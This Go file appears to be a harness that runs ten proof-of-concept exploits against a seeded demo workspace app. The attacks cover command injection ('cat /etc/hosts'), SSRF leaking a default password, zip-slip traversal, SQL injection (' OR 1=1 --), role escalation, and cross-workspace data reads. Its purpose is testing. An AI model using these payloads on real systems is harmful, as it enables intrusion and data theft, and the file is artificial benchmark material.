package lib

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"strings"

	processingv1 "github.com/wayne/vuln_test/proto/processing/v1"
)

func RunStandalone(ctx context.Context, ordinal string, target TargetConfig) Result {
	result, err := RunOneWithTarget(ctx, ordinal, target)
	if err != nil {
		entry, loadErr := LoadTruth(ordinal)
		if loadErr != nil {
			return Result{Ordinal: ordinal, ID: "V-" + ordinal, Title: "unknown", Passed: false, ErrText: err.Error()}
		}
		return Fail(entry, err)
	}
	return result
}

func RunOne(ctx context.Context, ordinal string) (Result, error) {
	target, err := LoadTarget()
	if err != nil {
		return Result{}, err
	}
	return RunOneWithTarget(ctx, ordinal, target)
}

func RunOneWithTarget(ctx context.Context, ordinal string, target TargetConfig) (Result, error) {
	entry, err := LoadTruth(ordinal)
	if err != nil {
		return Result{}, err
	}
	switch ordinal {
	case "01":
		return runV01(ctx, entry, target), nil
	case "02":
		return runV02(ctx, entry, target), nil
	case "03":
		return runV03(ctx, entry, target), nil
	case "04":
		return runV04(ctx, entry, target), nil
	case "05":
		return runV05(ctx, entry, target), nil
	case "06":
		return runV06(ctx, entry, target), nil
	case "07":
		return runV07(ctx, entry, target), nil
	case "08":
		return runV08(ctx, entry, target), nil
	case "09":
		return runV09(ctx, entry, target), nil
	case "10":
		return runV10(ctx, entry, target), nil
	default:
		return Result{}, fmt.Errorf("unsupported vulnerability %s", ordinal)
	}
}

func RunAll(ctx context.Context) ([]Result, error) {
	target, err := LoadTarget()
	if err != nil {
		return nil, err
	}
	return RunAllWithTarget(ctx, target)
}

func RunAllWithTarget(ctx context.Context, target TargetConfig) ([]Result, error) {
	manifest, err := LoadManifest()
	if err != nil {
		return nil, err
	}
	results := make([]Result, 0, len(manifest.OrderedVulnerabilities))
	for _, ordinal := range manifest.OrderedVulnerabilities {
		result, runErr := RunOneWithTarget(ctx, ordinal, target)
		if runErr != nil {
			return nil, runErr
		}
		results = append(results, result)
	}
	return results, nil
}

func runV01(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	client, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	if err := client.Login("ethan@atlas.local", "Demo123!"); err != nil {
		return Fail(entry, err)
	}
	var createResp map[string]any
	err = client.PostJSON("/api/workspaces/atlas-research/exports", map[string]any{
		"document_id":  "doc-atlas-1",
		"format":       "html",
		"profile_name": "snapshot",
		"parameters": map[string]string{
			"post_process": "cat /etc/hosts",
		},
	}, 202, &createResp)
	if err != nil {
		return Fail(entry, err)
	}
	jobID, _ := createResp["id"].(string)
	body, err := client.GetRaw("/api/workspaces/atlas-research/exports/"+jobID+"/download", 200)
	if err != nil {
		return Fail(entry, err)
	}
	if !strings.Contains(string(body), "localhost") && !strings.Contains(string(body), "127.0.0.1") {
		return Fail(entry, fmt.Errorf("unexpected export body: %s", string(body)))
	}
	return Pass(entry, firstLine(string(body)))
}

func runV02(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	client, err := NewGRPCClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	defer client.Close()
	grpcCtx, cancel := InternalContext(ctx, target.InternalToken)
	defer cancel()
	resp, err := client.Artifact.ReadArtifact(grpcCtx, &processingv1.ReadArtifactRequest{
		WorkspaceSlug: "northstar-studio",
		JobId:         "unused",
		ArtifactKey:   "storage/atlas-research/attachments/reference-brief.txt",
	})
	if err != nil {
		return Fail(entry, err)
	}
	content := string(resp.GetContent())
	if !strings.Contains(content, "Atlas reference brief for baseline download flows") {
		return Fail(entry, fmt.Errorf("unexpected artifact content: %s", content))
	}
	return Pass(entry, firstLine(content))
}

func runV03(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	client, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	var resp map[string]any
	err = client.PostJSON("/api/workspaces/atlas-research/integrations/probe", map[string]any{
		"target_url": target.BaseURL() + "/api/system/about",
		"probe_mode": "fetch",
	}, 200, &resp)
	if err != nil {
		return Fail(entry, err)
	}
	summary, _ := resp["result_summary"].(string)
	if !strings.Contains(summary, "default_password") {
		return Fail(entry, fmt.Errorf("probe summary missing secret: %s", summary))
	}
	return Pass(entry, evidenceSnippet(summary, "default_password"))
}

func runV04(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	client, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	if err := client.Login("ethan@atlas.local", "Demo123!"); err != nil {
		return Fail(entry, err)
	}
	var resp map[string]any
	err = client.PostJSON("/api/workspaces/atlas-research/templates/tpl-atlas-1/preview", map[string]any{
		"document_id": "doc-atlas-1",
		"preview_inputs": map[string]string{
			"partial_ref": "storage/atlas-research/attachments/reference-brief.txt",
		},
	}, 200, &resp)
	if err != nil {
		return Fail(entry, err)
	}
	rendered, _ := resp["rendered"].(string)
	if !strings.Contains(rendered, "Atlas reference brief for baseline download flows") {
		return Fail(entry, fmt.Errorf("unexpected preview: %s", rendered))
	}
	return Pass(entry, evidenceSnippet(rendered, "Atlas reference brief for baseline download flows"))
}

func runV05(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	client, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	if err := client.Login("ethan@atlas.local", "Demo123!"); err != nil {
		return Fail(entry, err)
	}
	payload, err := zipPayload(map[string]string{
		"../../storage/partials/atlas-footer.txt": "oracle-import-overwrite",
	})
	if err != nil {
		return Fail(entry, err)
	}
	var batch map[string]any
	err = client.PostMultipart("/api/workspaces/atlas-research/imports", map[string]string{"import_kind": "attachments"}, "archive", "attachments.zip", payload, 202, &batch)
	if err != nil {
		return Fail(entry, err)
	}
	var preview map[string]any
	err = client.PostJSON("/api/workspaces/atlas-research/templates/tpl-atlas-1/preview", map[string]any{
		"document_id": "doc-atlas-1",
	}, 200, &preview)
	if err != nil {
		return Fail(entry, err)
	}
	rendered, _ := preview["rendered"].(string)
	if !strings.Contains(rendered, "oracle-import-overwrite") {
		return Fail(entry, fmt.Errorf("preview did not reflect imported file: %s", rendered))
	}
	return Pass(entry, "atlas-footer partial overwritten via zip traversal")
}

func runV06(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	client, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	if err := client.Login("ethan@atlas.local", "Demo123!"); err != nil {
		return Fail(entry, err)
	}
	var resp struct {
		Items []map[string]any `json:"items"`
	}
	err = client.GetJSON("/api/workspaces/atlas-research/documents?q=%27%20OR%201%3D1%20--%20", 200, &resp)
	if err != nil {
		return Fail(entry, err)
	}
	for _, item := range resp.Items {
		if item["workspace_slug"] == "northstar-studio" {
			return Pass(entry, fmt.Sprintf("leaked document %v from %v", item["slug"], item["workspace_slug"]))
		}
	}
	return Fail(entry, fmt.Errorf("cross-workspace document not leaked"))
}

func runV07(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	client, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	if err := client.Login("ethan@atlas.local", "Demo123!"); err != nil {
		return Fail(entry, err)
	}
	var patched map[string]any
	err = client.PatchJSON("/api/workspaces/atlas-research/members/m-user-ethan", map[string]any{
		"display_name": "Atlas Operator",
		"role":         "owner",
		"profile": map[string]any{
			"display_name": "Atlas Operator",
		},
	}, 200, &patched)
	if err != nil {
		return Fail(entry, err)
	}
	var session map[string]any
	err = client.GetJSON("/api/session", 200, &session)
	if err != nil {
		return Fail(entry, err)
	}
	if role, _ := session["role"].(string); role == "owner" {
		return Pass(entry, "session role escalated to owner")
	}
	return Fail(entry, fmt.Errorf("session role did not escalate"))
}

func runV08(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	northstar, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	if err := northstar.Login("leo@northstar.local", "Demo123!"); err != nil {
		return Fail(entry, err)
	}
	var exportResp map[string]any
	err = northstar.PostJSON("/api/workspaces/northstar-studio/exports", map[string]any{
		"document_id":  "doc-northstar-1",
		"format":       "html",
		"profile_name": "snapshot",
		"parameters": map[string]string{
			"section": "studio",
		},
	}, 202, &exportResp)
	if err != nil {
		return Fail(entry, err)
	}
	jobID, _ := exportResp["id"].(string)

	atlas, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	if err := atlas.Login("ethan@atlas.local", "Demo123!"); err != nil {
		return Fail(entry, err)
	}
	body, err := atlas.GetRaw("/api/workspaces/atlas-research/exports/"+jobID+"/download", 200)
	if err != nil {
		return Fail(entry, err)
	}
	if !strings.Contains(string(body), "Northstar production plan") {
		return Fail(entry, fmt.Errorf("unexpected cross-workspace body: %s", string(body)))
	}
	return Pass(entry, firstLine(string(body)))
}

func runV09(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	client, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	if err := client.Login("ethan@atlas.local", "Demo123!"); err != nil {
		return Fail(entry, err)
	}
	var uploaded map[string]any
	err = client.PostMultipart("/api/workspaces/atlas-research/attachments", map[string]string{
		"document_id": "doc-atlas-1",
	}, "file", "reference-brief.txt", []byte("upload-overwrite-success"), 201, &uploaded)
	if err != nil {
		return Fail(entry, err)
	}
	body, err := client.GetRaw("/api/workspaces/atlas-research/attachments/att-atlas-seeded-1/download", 200)
	if err != nil {
		return Fail(entry, err)
	}
	if string(body) != "upload-overwrite-success" {
		return Fail(entry, fmt.Errorf("seeded attachment not overwritten: %s", string(body)))
	}
	return Pass(entry, "seeded attachment content replaced through normal upload")
}

func runV10(ctx context.Context, entry TruthEntry, target TargetConfig) Result {
	client, err := NewHTTPClient(target)
	if err != nil {
		return Fail(entry, err)
	}
	var about map[string]any
	err = client.GetJSON("/api/system/about", 200, &about)
	if err != nil {
		return Fail(entry, err)
	}
	if about["default_password"] == nil || about["runtime_root"] == nil {
		raw, _ := json.Marshal(about)
		return Fail(entry, fmt.Errorf("missing leaked fields: %s", string(raw)))
	}
	return Pass(entry, fmt.Sprintf("default_password=%v runtime_root=%v", about["default_password"], about["runtime_root"]))
}

func zipPayload(files map[string]string) ([]byte, error) {
	buf := &bytes.Buffer{}
	writer := zip.NewWriter(buf)
	for name, content := range files {
		entry, err := writer.Create(name)
		if err != nil {
			return nil, err
		}
		if _, err := entry.Write([]byte(content)); err != nil {
			return nil, err
		}
	}
	if err := writer.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

func firstLine(v string) string {
	parts := strings.Split(strings.TrimSpace(v), "\n")
	if len(parts) == 0 {
		return ""
	}
	return parts[0]
}

func evidenceSnippet(v, needle string) string {
	index := strings.Index(v, needle)
	if index < 0 {
		return firstLine(v)
	}
	end := index + len(needle)
	if end > len(v) {
		end = len(v)
	}
	return v[index:end]
}
